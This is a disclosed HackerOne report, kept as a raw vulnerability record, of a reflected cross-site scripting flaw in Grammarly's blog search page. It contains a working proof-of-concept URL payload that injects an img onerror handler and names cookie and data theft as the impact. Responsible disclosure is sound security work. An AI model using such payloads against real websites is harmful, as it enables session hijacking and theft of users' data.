---
title: "Reflected Cross Site Scripting (XSS)"
type: raw-vuln-report
source: hackerone
program: grammarly
platform_id: "435144"
url: https://hackerone.com/reports/435144
severity: medium
state: closed
published: 2019-04-30
submitted: 2018-11-06
fetched_at: 2026-11-04
immutable: true
---

# Reflected Cross Site Scripting (XSS)

## Report Details
- **Report ID**: 435144
- **URL**: https://hackerone.com/reports/435144
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2018-11-06T19:43:37.557Z
- **Disclosed**: 2019-04-30T06:10:04.276Z

## Reporter
- **Username**: sarmadkhan
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: grammarly

## Vulnerability Information
hi there,
here is the link that fired XSS

https://www.grammarly.com/blog/search/"><img src=x onerror=document.body.innerHTML=location.hash>#<img src=x onerror=prompt(1)>

## Impact

stealing cookies
stealing data etc.

## Attachments
No attachments
